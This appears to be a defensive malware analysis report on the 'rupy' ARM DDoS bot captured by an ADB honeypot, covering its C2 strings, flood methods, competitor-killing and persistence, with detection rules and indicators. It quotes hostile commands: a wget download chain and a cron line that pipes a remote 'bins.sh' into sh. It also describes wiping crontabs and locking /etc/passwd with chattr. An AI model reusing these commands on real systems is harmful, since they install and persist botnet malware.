# 08 — Bot `rupy` (ADB, captured 2026-12-09)

Static analysis of the ARM binary. No address was contacted.

Files in this folder: [adb_rupy_install.txt](adb_rupy_install.txt) (received commands), [decompiled/](decompiled/rupy_arm_a49e3a7b.c) (Ghidra, 510 functions), [strings/](strings/rupy_strings.txt).

## 1. Capture

`77.239.124[.]18` connects to the honeypot's ADB port on `2026-12-09` at `09:14:08 UTC` (user `root`) and runs in sequence:

| Command | Purpose |
|---|---|
| `sh -c 'echo zz > /data/local/tmp/z1'` then `stat -c %s /data/local/tmp/z1` | checks that the device can be written to and read from (anti-honeypot test) |
| `which base64` | checks which tools are available |
| `getprop ro.product.cpu.abi; getprop ro.product.model; getprop ro.build.version.release` | architecture, model, Android version |
| `cd /data/local/tmp; busybox wget -q -O rupybin <url> \|\| wget -q -O rupybin <url> \|\| …` | downloads the bot as `rupybin` (five variants: `busybox`, `wget`, `toybox`, with an IP address and with the name `77-239-124-172.sslip.io`) |

`<url>` = `hxxp://77.239.124[.]172:8732/k9m2x7q4/w3e8r1t6v5/a7s2d9f4g1/d5s2x9`. The path is made of three random segments, probably a protection against server scanning. The command is logged truncated after `SZ=$(s`: the final part (size check and execution) is not available.

## 2. The file

| | |
|---|---|
| Name on the server | `d5s2x9` |
| SHA-256 | `a49e3a7b94323e418260fb6f93fa0cffc4689ab7c928fc9d8f70f42a20f9d8a0` |
| Size | 167860 bytes |
| Format | ELF 32-bit ARM EABI5, static-pie, with symbols (`GNU C17 11.2.1`, `-march=armv5t`) |

## 3. C2 protocol (cleartext)

The address and port are in the binary: **`77.239.124[.]172`** and **`8732`**. Messages found:

| String | Use |
|---|---|
| `BOT %s` | presumably the handshake; next to it the binary builds an identifier from a MAC address (`eth0`, `wlan0`) |
| `[BOT] connected`, `[BOT] delay %ds` | connection status messages |
| `PING` | liveness check |
| `STATS\|%d\|%d\|%llu\|%llu\|%s\n` | periodic statistics (`stats_thread` thread) |
| `attack` | attack command; the internal log writes `[ATK] %s %s:%d for %ds` (method, target, port, duration) |

The full format of the `attack` command was not reconstructed.

## 4. Attack methods

Names found in the binary: `ntp`, `tls`, `tlsplus`, `tlsplusbypass`, `priv7`, `http-max`/`httpmax`, `https-ai`, `udpspoof`, `udp`, `udpraw`, `pps`, `ppsraw`, `std`, `hex`, `udp-game`, `tcp`, `tcp-home`, `home-hold`, `mix`, `fivem`, `ovh`, `ping`. Worker functions: `udp_worker`, `tcp_worker`, `l7_worker`, `ping_worker`, `build_clienthello` (hand-built TLS ClientHello message).

HTTP requests use varying `User-Agent` values and random `Referer` values (`google.com`, `bing.com`, `facebook.com`, `reddit.com`, `t.co`); the `fivem` variant uses `User-Agent: CitizenFX/1.0`.

The binary also contains a list of addresses (in order of appearance): seven NIST time servers (`132.163.4.101`–`103`, `128.138.140.44`, `129.6.15.28`–`30`), three other addresses (`98.175.203[.]200`, `162.159.200[.]123`, `185.33.240[.]170`) and five addresses with port `8080` (`45.76.112[.]74`, `138.68.60[.]15`, `159.89.112[.]234`, `165.227.140[.]161`, `51.79.179[.]125`). Their role was not verified: the order and the presence of the `ntp` method suggest a list of NTP servers, and a list of proxies for the `CONNECT %s:%d` requests. They are not included in the IOC feeds because they may be legitimate services.

## 5. Competitor elimination (`killer`)

- kills processes whose name or path recalls `kaiten`, `gafgyt`, `mirai`, `meerkat`, `qbot`, `bashlite`, `tsunami`, `remaiten`, `sora`, `hajime` and others (`/tmp/kaiten`, `/tmp/gafgyt`, `/var/tmp/meerkat`, `/dev/shm/mirai`, …);
- kills whatever listens on suspicious ports (`netstat -tulpn`);
- deletes competitors' traces: crontab entries with those names, `/etc/cron.d/meerkat`, `/etc/cron.d/mirai`, `/etc/init.d/{meerkat,mirai,kaiten}`, the matching systemd services, and also **all** of `/etc/cron.d/*`, `/etc/crontab`, `/var/spool/cron/*` and `crontab -r`.

## 6. Persistence and protection

| Mechanism | Detail |
|---|---|
| Hidden copies | `/usr/bin/.systemd-update`, `/lib/.udev`, `/boot/.init`, `/usr/local/bin/.sysupd` |
| Cron | `@reboot <path>` line and, every 30 minutes, `wget -q -O- http://<address>:<port>/bins.sh \| sh` (the two `%s` are the C2 address and port) |
| Startup | `/etc/rc.local` (line before `exit 0`), `/etc/profile`, `/etc/init.d/rupy`, `/etc/systemd/system/rupy.service` |
| Watchdog | `watchdog_thread` and `pgrep -f sysupd \|\| /usr/local/bin/.sysupd &` |
| Protection | `/tmp/.system-lock`, `chattr +i` on `/tmp/.system-lock/.locked`, **`/etc/passwd` and `/etc/shadow`** (prevents password changes) |
| Camouflage | process name `[kworker/0:0]` and `sshd:` |

## 7. Detection

| Where | What to look for |
|---|---|
| Network (inbound) | ADB session with `echo zz > /data/local/tmp/z1`, then `stat`, `which base64` and `getprop` |
| Network (outbound) | `hxxp://77.239.124[.]172:8732/…` and `77-239-124-172.sslip[.]io` |
| Host | `/usr/local/bin/.sysupd`, `/etc/init.d/rupy`, `rupy.service`, `/tmp/.system-lock`, `i` flag on `/etc/passwd` (`lsattr`) |
| File | `Rupy_Bot_ARM` rule in [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) |

## 8. Indicators

| Type | Value | Role |
|---|---|---|
| IPv4 | `77.239.124[.]18` | ADB source |
| IPv4 | `77.239.124[.]172:8732` | staging and C2 |
| Domain | `77-239-124-172.sslip[.]io` | C2 alias |
| Path | `/k9m2x7q4/w3e8r1t6v5/a7s2d9f4g1/d5s2x9` | bot file |

The same `/24` (`77.239.124[.]0/24`) hosts `77.239.124[.]166`, the C2 documented in [`02_Mirai_HTTP_Stager`](../../../Mirai/Bot_DDoS/02_Mirai_HTTP_Stager). It is not proven to be the same operator.

## 9. Limitations

- The binary was not executed; protocol and methods are derived from strings and symbols.
- The `attack` format and the logic of `tlsplus`, `priv7`, `https-ai` were not reconstructed.
- The final part of the install command is not logged.
